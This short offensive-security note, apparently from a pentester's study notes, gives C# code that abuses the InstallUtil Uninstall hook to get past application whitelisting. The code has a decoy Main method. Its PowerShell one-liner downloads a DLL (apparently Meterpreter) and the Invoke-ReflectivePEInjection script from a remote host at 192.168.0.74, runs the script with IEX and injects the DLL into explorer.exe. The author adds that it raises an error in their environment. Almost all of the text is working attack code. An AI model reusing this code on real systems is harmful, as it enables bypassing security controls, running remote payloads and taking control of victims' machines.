# Reflective Injection

Use Invoke-ReflectivePEInjection.ps1 to inject malicious DLL

```csharp
using System;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using System.Threading.Tasks;
using System.Management.Automation;
using System.Management.Automation.Runspaces;
using System.Configuration.Install;

namespace appbypassinstallutil
{
    internal class Program
    {   
        static void Main(string[] args)
        {   
            Console.WriteLine("This is the main method which is a decoy");
        }   
    }   

    [System.ComponentModel.RunInstaller(true)]
    public class Sample : System.Configuration.Install.Installer
    {   
        public override void Uninstall(System.Collections.IDictionary savedState)
        {   
            // String cmd = "$ExecutionContext.SessionState.LanguageMode | Out-File -FilePath C:\\Users\\vuln\\test.txt";
            // One line to inject malicious DLL into explorer process
            String cmd = "$bytes = (New-Object System.Net.WebClient).DownloadData('http://192.168.0.74/met.dll');(New-Object System.Net.WebClient).DownloadString('http://192.168.0.74/Invoke-ReflectivePEInjection.ps1') | IEX; $procid = (Get-Process -Name explorer).Id; Invoke-ReflectivePEInjection -PEBytes $bytes -ProcId $procid";
            Runspace rs = RunspaceFactory.CreateRunspace();
            rs.Open();

            PowerShell ps = PowerShell.Create();
            ps.Runspace = rs; 
            ps.AddScript(cmd);
            ps.Invoke();
            rs.Close();
        }   
    }   
}
```

<mark style="color:red;">**It will raise error in my environment !!!**</mark>
